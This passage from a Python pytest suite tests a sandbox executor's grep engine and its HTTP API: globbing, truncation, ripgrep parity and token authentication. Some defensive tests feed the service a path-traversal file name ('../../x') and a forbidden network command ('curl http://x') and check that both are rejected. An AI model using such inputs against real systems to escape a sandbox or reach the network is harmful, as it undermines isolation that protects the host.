            ("src/main.py", 1, "def alpha():"),
        ]

    async def test_regex_and_ignore_case(self, sandbox: SandboxExecutor) -> None:
        resp = await sandbox.grep(GrepRequest(pattern=r"^beta\b", files=GREP_FILES))
        assert resp.matches == []
        resp = await sandbox.grep(
            GrepRequest(pattern=r"^beta\b", files=GREP_FILES, ignore_case=True)
        )
        assert [(m.path, m.line_number) for m in resp.matches] == [("docs/a.md", 2)]

    @pytest.mark.parametrize(
        ("glob", "paths"),
        [
            ("*.md", {"docs/a.md"}),
            ("docs/*", {"docs/a.md", "docs/b.txt"}),
            ("**/*.py", {"src/main.py"}),
            ("*.rs", set()),
        ],
    )
    async def test_path_glob(self, sandbox: SandboxExecutor, glob: str, paths: set[str]) -> None:
        resp = await sandbox.grep(GrepRequest(pattern="alpha", files=GREP_FILES, path_glob=glob))
        assert {m.path for m in resp.matches} == paths

    async def test_max_matches_truncates(self, sandbox: SandboxExecutor) -> None:
        files = {"big.log": b64("".join(f"hit {i}\n" for i in range(500)))}
        resp = await sandbox.grep(GrepRequest(pattern="hit", files=files, max_matches=10))
        assert resp.truncated is True
        assert [m.line_number for m in resp.matches] == list(range(1, 11))

    async def test_exact_max_matches_is_not_truncated(self, sandbox: SandboxExecutor) -> None:
        files = {"f": b64("hit\nhit\n")}
        resp = await sandbox.grep(GrepRequest(pattern="hit", files=files, max_matches=2))
        assert resp.truncated is False and len(resp.matches) == 2

    async def test_invalid_regex(self, sandbox: SandboxExecutor) -> None:
        with pytest.raises(InvalidInputError, match="regex"):
            await sandbox.grep(GrepRequest(pattern="(unclosed", files=GREP_FILES))

    async def test_no_files(self, sandbox: SandboxExecutor) -> None:
        resp = await sandbox.grep(GrepRequest(pattern="x"))
        assert resp.matches == [] and resp.truncated is False

    def test_long_lines_are_clipped(self) -> None:
        matches, _ = python_grep(
            {"f": ("x" * 5000).encode()},
            "x",
            path_glob=None,
            max_matches=5,
            ignore_case=False,
            max_line_chars=100,
        )
        assert len(matches[0].line) == 101 and matches[0].line.endswith("…")

    @pytest.mark.parametrize(
        ("path", "glob", "expected"),
        [
            ("a/b/c.md", "*.md", True),
            ("a/b/c.md", "a/*/c.md", True),
            ("c.md", "**/*.md", True),
            ("a/c.md", "**/*.md", True),
            ("a/c.md", "b/*.md", False),
            ("a/c.md", "./a/*.md", True),
        ],
    )
    def test_glob_matches(self, path: str, glob: str, expected: bool) -> None:
        assert glob_matches(path, glob) is expected

    def test_parse_rg_line(self) -> None:
        m = parse_rg_line(b"./docs/a.md\x0012:some: text\r\n", 1000)
        assert m is not None
        assert (m.path, m.line_number, m.line) == ("docs/a.md", 12, "some: text")
        assert parse_rg_line(b"garbage\n", 1000) is None
        assert parse_rg_line(b"p\x00notanumber:x\n", 1000) is None

    def test_ripgrep_required_but_missing(
        self, monkeypatch: pytest.MonkeyPatch, work_root: Path
    ) -> None:
        monkeypatch.setattr(executor_mod.shutil, "which", lambda _name: None)
        with pytest.raises(SandboxUnavailableError):
            SandboxExecutor(SandboxConfig(work_root=work_root, use_ripgrep=True))

    @pytest.mark.skipif(not HAS_RIPGREP, reason="ripgrep binary not installed")
    async def test_ripgrep_engine_matches_python_engine(self, work_root: Path) -> None:
        rg = SandboxExecutor(SandboxConfig(work_root=work_root, use_ripgrep=True))
        py = SandboxExecutor(SandboxConfig(work_root=work_root, use_ripgrep=False))
        req = GrepRequest(pattern="alpha", files=GREP_FILES)
        rg_resp, py_resp = await rg.grep(req), await py.grep(req)
        assert rg_resp.engine is GrepEngine.RIPGREP
        assert rg_resp.matches == py_resp.matches
        trunc = await rg.grep(GrepRequest(pattern="alpha", files=GREP_FILES, max_matches=2))
        assert trunc.truncated is True and len(trunc.matches) == 2
        assert leftover_jobs(work_root) == []


# =============================================================================================
# HTTP API
# =============================================================================================


@pytest.fixture
def client_factory(work_root: Path):
    def make(token: str | None = "") -> httpx.AsyncClient:
        app = create_app(
            SandboxExecutor(SandboxConfig(work_root=work_root, use_ripgrep=False)),
            shared_token=token,
        )
        return httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url="http://sbx")

    return make


class TestApi:
    async def test_health(self, client_factory) -> None:
        async with client_factory() as client:
            resp = await client.get("/health")
        assert resp.status_code == 200
        body = resp.json()
        assert body["status"] == "ok"
        assert body["isolation_mode"] in {"landlock", "ephemeral_subprocess"}
        assert body["ripgrep_available"] is False

    async def test_exec_endpoint(self, client_factory) -> None:
        async with client_factory() as client:
            resp = await client.post(
                "/v1/exec",
                json={
                    "command": "python -c 'print(open(\"in.txt\").read().upper())' > out.txt",
                    "files": {"in.txt": b64("hello")},
                },
            )
        assert resp.status_code == 200, resp.text
        body = resp.json()
        assert body["exit_code"] == 0
        assert unb64(body["created_files"]["out.txt"]) == b"HELLO\n"

    async def test_exec_path_traversal_is_400(self, client_factory) -> None:
        async with client_factory() as client:
            resp = await client.post(
                "/v1/exec", json={"command": "true", "files": {"../../x": b64("x")}}
            )
        assert resp.status_code == 400
        assert resp.json()["error"] == "PathTraversalError"

    async def test_exec_forbidden_is_403(self, client_factory) -> None:
        async with client_factory() as client:
            resp = await client.post("/v1/exec", json={"command": "curl http://x"})
        assert resp.status_code == 403
        assert resp.json()["error"] == "ForbiddenCommandError"

    async def test_exec_user_id_field_rejected(self, client_factory) -> None:
        async with client_factory() as client:
            resp = await client.post("/v1/exec", json={"command": "true", "user_id": "u2"})
        assert resp.status_code == 422

    async def test_grep_endpoint(self, client_factory) -> None:
        async with client_factory() as client:
            resp = await client.post(
                "/v1/grep", json={"pattern": "alpha", "files": GREP_FILES, "path_glob": "*.md"}
            )
        assert resp.status_code == 200
        body = resp.json()
        assert body["engine"] == "python"
        assert [m["line_number"] for m in body["matches"]] == [1, 3]

    async def test_grep_invalid_regex_is_400(self, client_factory) -> None:
        async with client_factory() as client:
            resp = await client.post("/v1/grep", json={"pattern": "(", "files": {}})
        assert resp.status_code == 400

    async def test_shared_token_enforced(self, client_factory) -> None:
        async with client_factory(token="t0ken") as client:
            assert (await client.get("/health")).status_code == 200
            assert (await client.post("/v1/exec", json={"command": "true"})).status_code == 401
            bad = await client.post(
                "/v1/exec", json={"command": "true"}, headers={"Authorization": "Bearer nope"}
            )
            assert bad.status_code == 401
            ok = await client.post(
                "/v1/exec", json={"command": "true"}, headers={"Authorization": "Bearer t0ken"}
            )
            assert ok.status_code == 200
